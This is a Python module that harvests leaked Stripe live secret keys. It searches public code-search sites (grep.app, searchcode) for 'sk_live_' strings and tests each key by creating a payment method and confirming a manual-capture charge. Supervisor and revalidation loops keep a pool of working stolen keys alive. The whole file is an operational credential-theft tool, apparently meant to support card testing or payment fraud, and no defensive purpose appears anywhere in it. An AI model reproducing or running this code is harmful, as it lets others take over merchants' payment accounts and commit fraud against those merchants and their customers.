import asyncio, logging, random, re, time
import config as C, keys, http_client, storage

log = logging.getLogger("harvest")
KEY_RE = re.compile(r"\b(sk_live_[0-9a-zA-Z]{20,99})\b")
_boot = asyncio.Lock()
_last = 0.0
QUERIES = ["sk_live_", "sk_live_51", "sk_live_51H", "sk_live_51K", "sk_live_51M", "sk_live_51N"]

async def _grepapp(page, q):
    try:
        r = await http_client.req("GET", "https://grep.app/api/search",
                                  params={"q": q, "page": page}, timeout=15)
        if r.status != 200: return set()
        j = await r.json()
    except Exception: return set()
    o = set()
    for h in (j.get("hits") or {}).get("hits", []):
        o.update(KEY_RE.findall(re.sub(r"<[^>]+>", "", h.get("content", {}).get("snippet", ""))))
    return o

async def _searchcode(page):
    try:
        r = await http_client.req("GET", "https://searchcode.com/api/codesearch_I/",
                                  params={"q": "sk_live_", "per_page": 100, "p": page}, timeout=15)
        if r.status != 200: return set()
        j = await r.json()
    except Exception: return set()
    o = set()
    for res in j.get("results", []):
        for ln in (res.get("lines") or {}).values():
            o.update(KEY_RE.findall(re.sub(r"<[^>]+>", "", ln)))
    return o

async def validate_deep(key):
    h = {"Authorization": f"Bearer {key}"}
    try:
        r = await http_client.req("GET", f"{C.STRIPE}/balance", headers=h, timeout=12)
        if r.status != 200: return False
        r = await http_client.req("POST", f"{C.STRIPE}/payment_methods",
                                  data=C.TEST_CARD, headers=h, timeout=16)
        b = await r.json()
        if "error" in b: return False
        p = {"amount":"50","currency":"usd","payment_method":b["id"],
             "payment_method_types[]":"card","confirm":"true",
             "capture_method":"manual","return_url":C.RETURN_URL}
        r = await http_client.req("POST", f"{C.STRIPE}/payment_intents",
                                  data=p, headers=h, timeout=20)
        b = await r.json()
        if "error" in b: return False
        if b.get("status") == "requires_capture":
            await http_client.req("POST", f"{C.STRIPE}/payment_intents/{b['id']}/cancel",
                                  headers=h, timeout=12)
        return True
    except Exception: return False

async def harvest(limit=80, deep=True):
    cand = set(); tasks = []
    for _ in range(8):
        tasks.append(_grepapp(random.randint(1, 200), random.choice(QUERIES)))
        tasks.append(_searchcode(random.randint(1, 25)))
    for r in await asyncio.gather(*tasks): cand |= r
    cand -= keys.SEEN
    cand = list(cand)[:limit]
    if not cand: return 0
    ok = await asyncio.gather(*(validate_deep(k) if deep else _light(k) for k in cand))
    add = 0
    for k, g in zip(cand, ok):
        if g and keys.add(k): add += 1
    keys.prune()
    log.info("harvest +%d/%d", add, len(cand))
    return add

async def _light(key):
    try:
        r = await http_client.req("GET", f"{C.STRIPE}/balance",
                                  headers={"Authorization": f"Bearer {key}"}, timeout=12)
        return r.status == 200
    except Exception: return False

async def ensure(target=None):
    global _last
    target = target or storage.MIN_KEYS
    if len(keys.alive()) >= target: return len(keys.alive())
    async with _boot:
        if len(keys.alive()) >= target: return len(keys.alive())
        now = time.monotonic()
        if len(keys.alive()) >= 3 and now - _last < 10: return len(keys.alive())
        _last = now
        await harvest(max(60, (target - len(keys.alive())) * 6))
    return len(keys.alive())

async def revalidate():
    while True:
        await asyncio.sleep(C.REVALIDATE + random.randint(0, 60))
        try:
            pool = [k for k in keys.KEYS if k["alive"]]
            if pool:
                res = await asyncio.gather(*(validate_deep(k["key"]) for k in pool))
                for k, ok in zip(pool, res):
                    if not ok: k["alive"] = False
                keys.prune()
            if len(keys.alive()) < storage.MIN_KEYS: await harvest(60)
        except Exception as e:
            log.warning("revalidate: %s", e)

async def supervisor():
    while True:
        try:
            if len(keys.alive()) < storage.MIN_KEYS:
                await harvest((storage.MIN_KEYS - len(keys.alive())) * 6)
            keys.prune()
        except Exception as e:
            log.warning("sup: %s", e)
        await asyncio.sleep(40 + random.randint(0, 25))